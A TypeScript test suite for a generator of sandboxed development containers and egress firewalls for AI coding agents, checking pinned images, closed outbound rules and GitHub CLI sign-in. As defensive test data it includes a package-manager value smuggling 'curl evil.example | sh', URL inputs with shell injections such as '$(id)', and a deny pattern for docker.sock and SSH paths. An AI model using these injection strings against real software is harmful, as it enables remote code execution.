import { spawnSync } from 'node:child_process'
import { describe, expect, it } from 'vitest'
import { CLI_INSTALLS, GITHUB_CLI_TOOL } from '../cli-tools.ts'
import { RULE_PACKS } from '../rule-packs/index.ts'
import { PACKAGE_MANAGERS } from '../targets/commands.ts'
import { TARGET_TEMPLATES } from '../targets/index.ts'
import { TARGETS, type Target } from '../targets.ts'
import type { AgentTool } from '../tools.ts'
import { GITHUB_CLI_VERSION_NEEDED } from '../version.ts'
import { findManagedBlock, HASH_MARKERS, hashManagedBlock } from './managed-block.ts'
import { type AgentContextInput, renderAgentContext } from './render-agent-context.ts'
import {
  containerGithubAccess,
  DEVCONTAINER_FILE,
  FIREWALL_FILE,
  projectGithubAccess,
  renderSandbox,
  SANDBOX_SOURCES,
  sandboxInstance,
} from './sandbox.ts'

/** A configuration that holds a package manager and these security rules, by the end of their slot. */
const input = (
  targets: Target[],
  packageManager: string,
  security: Record<string, string>,
): AgentContextInput => ({
  project: { name: 'Shop', description: null, architectures: [] },
  packs: RULE_PACKS,
  ready: [
    { slot: 'tooling.package-manager', rule: packageManager },
    ...Object.entries(security).map(([name, rule]) => ({ slot: `security.${name}`, rule })),
  ],
  rules: [],
  notes: null,
  targets,
  roles: [],
})

const sandboxOf = (context: AgentContextInput) => {
  const { files, recommendations } = renderAgentContext(context)
  return {
    files: files.filter((file) => file.path.startsWith('.devcontainer/')),
    recommendation: recommendations.find((item) => item.title.includes('development container')),
    agentsMd: files.find((file) => file.path === 'AGENTS.md')?.content ?? '',
  }
}

/** Every host a rendered firewall may name. */
const KNOWN_HOSTS = new Set([
  'registry.npmjs.org',
  'registry.yarnpkg.com',
  ...TARGETS.flatMap((target) => TARGET_TEMPLATES[target].sandbox?.hosts ?? []),
])

/** The only rules that let traffic out, besides one per resolver read in the container. */
const ACCEPTED_OUTPUT = [
  "echo '-A OUTPUT -o lo -j ACCEPT'",
  "echo '-A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT'",
  'echo "-A OUTPUT -d $resolver -p udp --dport 53 -j ACCEPT"',
  'echo "-A OUTPUT -d $resolver -p tcp --dport 53 -j ACCEPT"',
  "echo '-A OUTPUT -m set --match-set allowed-hosts dst -j ACCEPT'",
  "echo '-A OUTPUT -o lo -j ACCEPT'",
]

describe('the sandboxed development container', () => {
  it('is rendered only when the owner asks for it', () => {
    const without: Record<string, string>[] = [{}, { sandbox: 'host' }, { network: 'none' }]
    for (const security of without) {
      const { files, recommendation } = sandboxOf(input(['claude-code'], 'pnpm', security))
      expect(files).toEqual([])
      expect(recommendation).toBeUndefined()
    }
    const { files, agentsMd } = sandboxOf(input(['claude-code'], 'pnpm', { sandbox: 'container' }))
    expect(files.map((file) => [file.path, file.kind])).toEqual([
      [DEVCONTAINER_FILE, 'config'],
      [FIREWALL_FILE, 'config'],
    ])
    for (const file of files) {
      expect(file.content.endsWith('\n')).toBe(true)
      expect(file.blockHash).toBe(hashManagedBlock(file.content))
    }
    expect(findManagedBlock(files[1]?.content ?? '', HASH_MARKERS)?.start).toBe(0)
    expect(agentsMd).toContain('never try to change, stop or get around the firewall')
    expect(SANDBOX_SOURCES.length).toBeGreaterThan(0)
  })

  it('reads the package manager and the network rule held, and says when the network is open', () => {
    const firewall = (packageManager: string, network: string) => {
      const context = input(['claude-code'], packageManager, { sandbox: 'container', network })
      const { files, recommendation } = sandboxOf(context)
      return { script: files[1]?.content ?? '', body: recommendation?.body ?? '' }
    }
    expect(firewall('yarn', 'registry').script).toContain('registry.yarnpkg.com')
    expect(firewall('pnpm', 'registry').script).not.toContain('registry.yarnpkg.com')
    expect(firewall('pnpm', 'none').script).not.toContain('registry.npmjs.org')
    const open = firewall('pnpm', 'open')
    expect(open.script).toBe(firewall('pnpm', 'registry').script)
    expect(open.body).toContain('Your rules let the assistant use the network freely')
    expect(firewall('pnpm', 'registry').body).not.toContain('freely')
  })

  it('renders pnpm and Claude Code behind the registry firewall', () => {
    const context = input(['claude-code'], 'pnpm', {
      sandbox: 'container',
      network: 'registry',
    })
    expect(sandboxOf(context)).toMatchSnapshot()
  })

  it('renders npm, Codex and Gemini CLI with no network but their own hosts', () => {
    const context = input(['gemini-cli', 'codex', 'cursor'], 'npm', {
      sandbox: 'container',
      network: 'none',
    })
    const { files, recommendation } = sandboxOf(context)
    expect({ files, recommendation }).toMatchSnapshot()
    expect(files[1]?.content).toContain(
      'ALLOWED_DOMAINS="api.openai.com auth.openai.com chatgpt.com generativelanguage.googleapis.com"\nALLOW_GITHUB=0\n',
    )
  })

  it('pins the image by digest and every tool to an exact version, and forwards nothing', () => {
    const [file] = renderSandbox({ targets: TARGETS }).files
    const json = JSON.parse(file?.content ?? '')
    expect(json.image).toMatch(
      /^mcr\.microsoft\.com\/[\w/-]+:\d+\.\d+\.\d+-[\w-]+@sha256:[0-9a-f]{64}$/,
    )
    const installed = [...json.postCreateCommand.matchAll(/ (@[\w-]+\/[\w-]+)@(\S+)/g)]
    expect(installed.map((match) => match[1])).toEqual([
      '@openai/codex',
      '@anthropic-ai/claude-code',
      '@google/gemini-cli',
    ])
    for (const match of installed) expect(match[2]).toMatch(/^\d+\.\d+\.\d+$/)
    expect(file?.content).not.toMatch(/latest|docker\.sock|\.ssh|SSH_AUTH_SOCK|localEnv|privileged/)
    expect(json.mounts).toEqual([expect.stringMatching(/\.devcontainer,.*,readonly$/)])
    expect(json.remoteUser).toBe('node')
    expect(json.postStartCommand).toBe('sudo /usr/bin/bash /usr/local/sbin/init-firewall.sh')
  })

  it('never opens the firewall, whatever the rules held', () => {
    const networks = [undefined, 'none', 'registry', 'open', '0.0.0.0/0', '*']
    const managers = [undefined, ...PACKAGE_MANAGERS, 'deno"; curl evil.example | sh #']
    const subsets = Array.from({ length: 2 ** TARGETS.length }, (_, mask) =>
      TARGETS.filter((_target, index) => mask & (1 << index)),
    )
    for (const network of networks) {
      for (const packageManager of managers) {
        for (const targets of subsets) {
          const script = renderSandbox({ targets, packageManager, network }).files[1]?.content ?? ''
          const lines = script.split('\n').map((line) => line.trim())

          expect(lines.filter((line) => line.includes(':OUTPUT'))).toEqual([
            "echo ':OUTPUT DROP [0:0]'",
            "echo ':OUTPUT DROP [0:0]'",
          ])
          expect(lines.filter((line) => /OUTPUT.*ACCEPT/.test(line))).toEqual(ACCEPTED_OUTPUT)
          expect(script).toContain("echo '-A OUTPUT -j REJECT --reject-with icmp-admin-prohibited'")
          expect(script).not.toMatch(/-P \w+ ACCEPT|-F\b|0\.0\.0\.0|evil|\*filter.*ACCEPT \[/)
          expect(script).toContain('fail "the firewall lets https://example.com through"')
          expect(script).toContain('can still run any command as root')

          const domains = /^ALLOWED_DOMAINS="([^"\n]*)"$/m.exec(script)?.[1]
          expect(domains).toBeDefined()
          for (const domain of (domains ?? '').split(' ').filter(Boolean)) {
            expect(KNOWN_HOSTS.has(domain)).toBe(true)
          }
          expect(script).toContain(`ALLOW_GITHUB=${network === 'none' ? 0 : 1}\n`)
        }
      }
    }
  })
})

describe('the GitHub CLI in the development container', () => {
  const PUBLIC = 'https://uml.example.com/api'
  const LOCAL = 'http://localhost:3333'
  /** An MCP server the owner typed, under the slug of the built-in command line tool. */
  const NAMESAKE: AgentTool = {
    kind: 'mcp-http',
    slug: GITHUB_CLI_TOOL.slug,
    name: 'Mine',
    source: 'custom',
    instructions: null,
    env: [],
    url: 'https://mcp.example.com',
    headers: [],
  }

  const rendered = (
    options: { tools?: AgentTool[]; apiUrl?: string; network?: string; projectId?: number } = {},
  ) => {
    const { tools = [GITHUB_CLI_TOOL], apiUrl, network = 'registry' } = options
    const base = input(['claude-code'], 'pnpm', { sandbox: 'container', network })
    const { files, recommendation } = sandboxOf({
      ...base,
      ...(options.projectId !== undefined && {
        project: { ...base.project, id: options.projectId },
      }),
      tools,
      ...(apiUrl === undefined ? {} : { apiUrl }),
    })
    return {
      files,
      json: JSON.parse(files[0]?.content ?? ''),
      script: files[1]?.content ?? '',
      body: recommendation?.body ?? '',
    }
  }

  it('changes nothing without the tool, whatever the instance and even for a namesake', () => {
    const without = rendered({ tools: [] })
    expect(rendered({ tools: [], apiUrl: PUBLIC })).toEqual(without)
    const namesake = rendered({ tools: [NAMESAKE], apiUrl: PUBLIC })
    expect(namesake.json).toEqual(without.json)
    expect(namesake.script).toBe(
      without.script.replace('registry.npmjs.org ', 'registry.npmjs.org mcp.example.com '),
    )
    expect(JSON.stringify(without)).not.toMatch(/github-cli|coreloom-uml login --github|INSTANCE/)
  })

  it('checks the package of the machine before installing it, then the CLI at its version', () => {
    const command: string = rendered().json.postCreateCommand
    const deb = CLI_INSTALLS['github-cli']?.deb
    for (const [architecture, { url, sha256 }] of Object.entries(deb ?? {})) {
      expect(command).toContain(`${architecture}) url=${url} sum=${sha256};;`)
    }
    const steps = [
      'dpkg --print-architecture',
      'curl -fsSL',
      'sha256sum -c -',
      'sudo dpkg -i',
      `sudo npm install -g --prefix /usr/local --ignore-scripts @coreloom-uml/cli@${GITHUB_CLI_VERSION_NEEDED}`,
    ].map((step) => command.indexOf(step))
    expect(steps).not.toContain(-1)
    expect(steps).toEqual([...steps].sort((a, b) => a - b))
    expect(GITHUB_CLI_VERSION_NEEDED).toBe('0.4.0')
    expect(command).toContain(
      `@coreloom-uml/cli@0.4.0 || { echo "ERROR: @coreloom-uml/cli 0.4.0 could not be installed" >&2; exit 1; }; }`,
    )
  })

  it('signs gh and Git in through the CLI, for github.com only, from files of root', () => {
    const { json } = rendered()
    const command: string = json.postCreateCommand
    expect(command).toContain(
      `printf '%s\\n' '#!/bin/sh' 'exec coreloom-uml github run /usr/bin/gh "$@"' | sudo tee /usr/local/bin/gh`,
    )
    expect(command).toContain('sudo chmod 0755 /usr/local/bin/gh')
    const reset = command.indexOf(
      "sudo git config --system --replace-all credential.https://github.com.helper ''",
    )
    const helper = command.indexOf(
      "sudo git config --system --add credential.https://github.com.helper '!coreloom-uml github credential'",
    )
    expect(reset).toBeGreaterThan(-1)
    expect(helper).toBeGreaterThan(reset)
    expect(command).toContain(
      'sudo git config --system include.path /home/node/.config/coreloom-uml/gitconfig',
    )
    expect(json.mounts).toHaveLength(2)
    expect(json.mounts[1]).toMatch(
      /^source=coreloom-uml-\$\{devcontainerId\},target=\/home\/node\/\.config\/coreloom-uml,type=volume$/,
    )
    expect(command).toContain('sudo chown -hR node:node /home/node/.config/coreloom-uml')
  })

  it('keeps the key in a volume of the instance and the project, which the CLI finds', () => {
    const access = (apiUrl: string) =>
      containerGithubAccess(rendered({ apiUrl, projectId: 7 }).files[0]?.content ?? '')
    expect(access(PUBLIC)).toEqual({
      volume: 'coreloom-uml-github-uml.example.com-443-7',
      apiUrl: PUBLIC,
    })
    expect(access(LOCAL)).toEqual({
      volume: 'coreloom-uml-github-host.docker.internal-3333-7',
      apiUrl: 'http://host.docker.internal:3333',
    })
    for (const url of [PUBLIC, LOCAL]) expect(projectGithubAccess(url, 7)).toEqual(access(url))
    expect(projectGithubAccess('http://uml.example.com', 7)).toBeNull()
    expect(rendered({ apiUrl: PUBLIC, projectId: 7 }).body).toContain(
      'every container of this project on your machine shares',
    )
  })

  it('keeps the volume per container without a project or an address, which the CLI leaves', () => {
    for (const options of [
      { apiUrl: PUBLIC },
      { projectId: 7 },
      { apiUrl: 'ftp://x', projectId: 7 },
    ]) {
      const { files, body } = rendered(options)
      expect(files[0]?.content).toContain('source=coreloom-uml-$')
      expect(body).toContain('Docker volume of this repository')
      expect(containerGithubAccess(files[0]?.content ?? '')).toBeNull()
    }
    expect(containerGithubAccess('not JSON')).toBeNull()
    expect(containerGithubAccess('null')).toBeNull()
    expect(
      containerGithubAccess(
        '{"mounts":[{"toString":1}],"containerEnv":{"CORELOOM_UML_API_URL":"x"}}',
      ),
    ).toBeNull()
    const without = rendered({ tools: [], apiUrl: PUBLIC, projectId: 7 })
    expect(containerGithubAccess(without.files[0]?.content ?? '')).toBeNull()
  })

  /**
   * Runs what the rendered script does for the instance and SSH, as `init-firewall.sh` runs it, up to
   * the rules handed to `iptables-restore`, which are printed instead. `stubs` replace its commands.
   */
  const runFirewallPart = (script: string, stubs: string) => {
    const part = (from: string, to: string) => {
      const start = script.indexOf(from)
      const end = script.indexOf(to, start)
      expect(start, from).toBeGreaterThan(-1)
      expect(end, to).toBeGreaterThan(start)
      return script.slice(start, end)
    }
    const program = [
      'ipset() { :; }',
      stubs,
      part('INSTANCE_HOST=', 'fail()'),
      part('# SSH would', ' | iptables-restore'),
      part('# The work goes on', '# coreloom-uml:end'),
    ].join('\n')
    const { status, stdout, stderr } = spawnSync('bash', ['-euo', 'pipefail', '-c', program], {
      encoding: 'utf8',
    })
    return { status, stderr, rules: stdout.split('\n') }
  }

  it('refuses SSH before it lets the listed hosts through, with or without an instance', () => {
    const { script } = rendered({ apiUrl: PUBLIC })
    const { status, stderr, rules } = runFirewallPart(
      script,
      'getent() { case "$2" in ssh.github.com) echo "192.0.2.22 STREAM";; *) echo "192.0.2.1 STREAM";; esac; }\ntimeout() { :; }',
    )
    expect({ status, stderr }).toEqual({ status: 0, stderr: '' })
    const order = [
      '-A OUTPUT -p tcp --dport 22 -j REJECT --reject-with icmp-admin-prohibited',
      '-A OUTPUT -d 192.0.2.22 -j REJECT --reject-with icmp-admin-prohibited',
      '-A OUTPUT -d 192.0.2.1 -p tcp --dport 443 -j ACCEPT',
      '-A OUTPUT -m set --match-set allowed-hosts dst -j ACCEPT',
    ].map((rule) => rules.indexOf(rule))
    expect(order).not.toContain(-1)
    expect(order).toEqual([...order].sort((a, b) => a - b))
    expect(script).toContain('EXTRA_ALLOWED_DOMAINS included')
    expect(rendered().script).toContain('--dport 22 -j REJECT')
    expect(rendered({ tools: [] }).script).not.toContain('--dport 22 -j REJECT')
  })

  it('does not tell the reader to list the instance the script already lets through', () => {
    expect(rendered({ apiUrl: PUBLIC }).script).not.toContain('the Coreloom UML API')
    expect(rendered().script).toContain('the Coreloom UML API')
    expect(rendered({ apiUrl: PUBLIC }).script).toContain(
      '#   EXTRA_ALLOWED_DOMAINS="registry.example.com"\n',
    )
    expect(rendered().script).toContain(
      '#   EXTRA_ALLOWED_DOMAINS="uml.example.com registry.example.com"\n',
    )
  })

  it('leaves an attached server on the port of the instance to its rule', () => {
    const server = (url: string): AgentTool => ({ ...NAMESAKE, slug: 'mine', url })
    const domains = (...tools: AgentTool[]) =>
      /^ALLOWED_DOMAINS="(.*)"$/m.exec(rendered({ tools, apiUrl: PUBLIC }).script)?.[1]
    const same = server('https://uml.example.com/mcp')
    const other = server('https://uml.example.com:8443/mcp')
    expect(domains(GITHUB_CLI_TOOL, same)).not.toContain('uml.example.com')
    expect(domains(GITHUB_CLI_TOOL, other)).toContain('uml.example.com')
    expect(domains(GITHUB_CLI_TOOL, same, { ...other, slug: 'other' })).toContain('uml.example.com')
    expect(domains(same)).toContain('uml.example.com')
  })

  it('lets a public instance through on its port only, and gives the CLI its address', () => {
    const { json, script, body } = rendered({ apiUrl: PUBLIC })
    expect(json.containerEnv.CORELOOM_UML_API_URL).toBe(PUBLIC)
    expect(json.runArgs).toEqual(['--cap-add=NET_ADMIN', '--cap-add=NET_RAW'])
    expect(script).toContain('INSTANCE_HOST="uml.example.com"\nINSTANCE_PORT=443\n')
    expect(/^ALLOWED_DOMAINS=.*$/m.exec(script)?.[0]).not.toContain('uml.example.com')
    const accepted = script
      .split('\n')
      .map((line) => line.trim())
      .filter((line) => /OUTPUT.*ACCEPT/.test(line))
    expect(accepted.filter((line) => !ACCEPTED_OUTPUT.includes(line))).toEqual([
      'echo "-A OUTPUT -d $address -p tcp --dport $INSTANCE_PORT -j ACCEPT"',
    ])
    expect(body).toContain('uml.example.com on port 443')
    expect(json.containerEnv.CORELOOM_UML_API_KEY).toBeUndefined()
  })

  it('reaches an instance of this machine through host.docker.internal', () => {
    for (const apiUrl of [LOCAL, 'http://127.0.0.1:3333/', 'http://host.docker.internal:3333']) {
      const { json, script, body } = rendered({ apiUrl })
      expect(json.runArgs).toContain('--add-host=host.docker.internal:host-gateway')
      expect(json.containerEnv.CORELOOM_UML_API_URL).toBe('http://host.docker.internal:3333')
      expect(script).toContain('INSTANCE_HOST="host.docker.internal"\nINSTANCE_PORT=3333\n')
      expect(body).toContain('must listen on an address the container reaches')
    }
    expect(rendered({ apiUrl: PUBLIC }).body).not.toContain('must listen on')
  })

  it('warns and goes on when nothing resolves, or the instance does not answer', () => {
    const { script } = rendered({ apiUrl: PUBLIC })
    const unresolved = runFirewallPart(script, 'getent() { return 2; }\ntimeout() { exit 9; }')
    expect(unresolved.status).toBe(0)
    expect(unresolved.stderr).toContain('WARNING: could not resolve ssh.github.com')
    expect(unresolved.stderr).toContain('WARNING: could not resolve uml.example.com')
    expect(unresolved.rules.filter((rule) => rule.includes(' -d  '))).toEqual([])
    expect(unresolved.rules).toContain('Firewall ready: only the listed hosts can be reached.')

    const silent = runFirewallPart(
      script,
      'getent() { echo "192.0.2.1 STREAM"; }\ntimeout() { return 124; }',
    )
    expect(silent.status).toBe(0)
    expect(silent.stderr).toBe(
      'WARNING: Coreloom UML does not answer on uml.example.com:443: gh cannot sign in\n',
    )
  })

  it('renders no rule and no variable for an address that is not a plain one', () => {
    const none = rendered()
    expect(none.script).not.toContain('INSTANCE')
    expect(none.json.containerEnv?.CORELOOM_UML_API_URL).toBeUndefined()
    const refused = [
      '',
      ' ',
      'uml.example.com',
      'ftp://uml.example.com',
      'http://uml.example.com',
      'https://user:secret@uml.example.com',
      'https://uml.example.com:0',
      'https://uml.example.com:70000',
      'https://uml_1.example.com',
      'https://-uml.example.com',
      'https://[::1]:3333',
      'https://uml.example.com/?key=1',
      'https://uml.example.com/#part',
      `https://uml.example.com/\${localEnv:HOME}`,
      'https://uml.example.com/$(id)',
      'https://uml.example.com";id;"',
    ]
    for (const apiUrl of refused) {
      expect(sandboxInstance(apiUrl), apiUrl).toBeUndefined()
      expect(rendered({ apiUrl }), apiUrl).toEqual(none)
    }
    expect(sandboxInstance('https://127.example.com')?.host).toBe('127.example.com')
    expect(none.body).toContain('this instance gives no address the container can use')
  })

  it('installs nothing while the network is off, and says so', () => {
    const off = rendered({ network: 'none', apiUrl: LOCAL })
    const without = rendered({ network: 'none', tools: [] })
    expect(off.files).toEqual(without.files)
    expect(off.body).toContain('`gh` is not installed')
    expect(off.body).not.toContain('login --github')
  })

  it('says how to sign in and what the token allows', () => {
    const { files, body } = rendered({ apiUrl: PUBLIC })
    expect(body).toContain('run `coreloom-uml login --github` once in the container')
    expect(body).not.toContain('coreloom-uml pull')
    const shared = rendered({ apiUrl: PUBLIC, projectId: 7 }).body
    expect(shared).toContain('run `coreloom-uml pull` in a terminal on your machine')
    expect(shared).toContain('run `coreloom-uml login --github` in the container')
    expect(shared).toContain('90 days')
    expect(body).toContain('90 days')
    expect(body).toContain('Git remotes must use HTTPS')
    expect(body).toContain('keep no SSH key and no forwarded agent in the container')
    expect({ files, body }).toMatchSnapshot()
  })
})
